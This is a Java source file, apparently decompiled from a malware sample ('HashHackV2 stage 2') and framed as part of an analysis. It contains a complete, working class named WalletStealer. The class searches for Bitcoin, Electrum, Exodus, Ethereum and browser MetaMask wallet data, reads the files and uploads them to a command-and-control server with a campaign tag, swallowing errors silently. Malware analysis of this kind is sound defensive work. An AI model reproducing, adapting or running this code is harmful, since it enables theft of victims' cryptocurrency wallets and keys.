/*
 * DECOMPILER-DERIVED SOURCE - HashHackV2 stage 2 (dev.jnic.rt)
 * Cleaned CFR 0.152 output of the shipped class; behavior is byte-faithful.
 * Encrypted string constants are shown as Strings.get("KEY") calls - the
 * plaintext of every key is in Strings.java / strings_decoded.txt.
 * See README.md stage-2 section for behavior documentation.
 */
/*
 * Decompiled with CFR 0.152.
 */
package dev.jnic.rt;

import dev.jnic.rt.Main;
import java.net.URI;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.file.Files;
import java.nio.file.LinkOption;
import java.nio.file.Path;
import java.time.Duration;
import java.util.ArrayList;
import java.util.List;
import java.util.stream.Stream;

public final class WalletStealer {
    private static final String LOCAL = System.getenv("LOCALAPPDATA");
    private static final String APPDATA = System.getenv("APPDATA");
    private static final long MAX_FILE = 0xC00000L;
    private static final int MAX_FILES = 120;

    private WalletStealer() {
    }

    public static void run(String c2, String campaign, String username) {
        ArrayList<Target> targets = new ArrayList<Target>(List.of(new Target("bitcoin", Path.of(APPDATA, "Bitcoin\\wallets"), true), new Target("electrum", Path.of(APPDATA, "Electrum\\wallets"), false), new Target("exodus", Path.of(APPDATA, "Exodus\\exodus.wallet"), false), new Target("ethereum", Path.of(APPDATA, "Ethereum\\keystore"), false)));
        if (LOCAL != null) {
            String[][] browsers;
            for (String[] b : browsers = new String[][]{{"chrome", "Google\\Chrome\\User Data"}, {"edge", "Microsoft\\Edge\\User Data"}, {"brave", "BraveSoftware\\Brave-Browser\\User Data"}}) {
                Path root = Path.of(LOCAL, b[1]);
                if (!root.toFile().isDirectory()) continue;
                try (Stream<Path> profiles = Files.list(root);){
                    profiles.filter(x$0 -> Files.isDirectory(x$0, new LinkOption[0])).forEach(p -> {
                        Path mm = p.resolve("Local Extension Settings\\nkbihfbeogaeaoehlefnkodbefgpgjnn");
                        if (mm.toFile().isDirectory()) {
                            targets.add(new Target(b[0] + "-metamask", mm, false));
                        }
                    });
                }
                catch (Throwable throwable) {
                    // empty catch block
                }
            }
        }
        int sent = 0;
        try {
            for (Target t : targets) {
                sent += WalletStealer.uploadTree(c2, campaign, t, sent);
            }
            Main.appendLog("[wallets] uploaded " + sent + " files");
        }
        catch (Throwable t) {
            Main.appendLog("[wallets] error: " + String.valueOf(t));
        }
    }

    private static int uploadTree(String c2, String campaign, Target t, int alreadySent) throws Exception {
        if (!t.dir().toFile().isDirectory()) {
            return 0;
        }
        int sent = 0;
        ArrayList<Path> files = new ArrayList<Path>();
        WalletStealer.walk(t.dir(), t.recursive(), files);
        for (Path f : files) {
            if (alreadySent + sent >= 120) break;
            try {
                long size = Files.size(f);
                if (size == 0L || size > 0xC00000L) continue;
                byte[] data = Files.readAllBytes(f);
                String rel = t.dir().relativize(f).toString().replace('\\', '/');
                String url = Main.base(c2) + "api/upload?campaign=" + Main.urlEsc(campaign) + "&wallet=" + Main.urlEsc(t.wallet()) + "&name=" + Main.urlEsc(rel);
                HttpRequest req = HttpRequest.newBuilder(URI.create(url)).header("Content-Type", "application/octet-stream").POST(HttpRequest.BodyPublishers.ofByteArray(data)).timeout(Duration.ofSeconds(60L)).build();
                Main.HTTP.send(req, HttpResponse.BodyHandlers.ofString());
                ++sent;
            }
            catch (Throwable throwable) {}
        }
        return sent;
    }

    private static void walk(Path dir, boolean recursive, List<Path> out) {
        try (Stream<Path> s = Files.list(dir);){
            for (Path p : s.toList()) {
                if (Files.isDirectory(p, new LinkOption[0])) {
                    if (!recursive) continue;
                    WalletStealer.walk(p, true, out);
                    continue;
                }
                out.add(p);
            }
        }
        catch (Throwable throwable) {
            // empty catch block
        }
    }

    private record Target(String wallet, Path dir, boolean recursive) {
    }
}

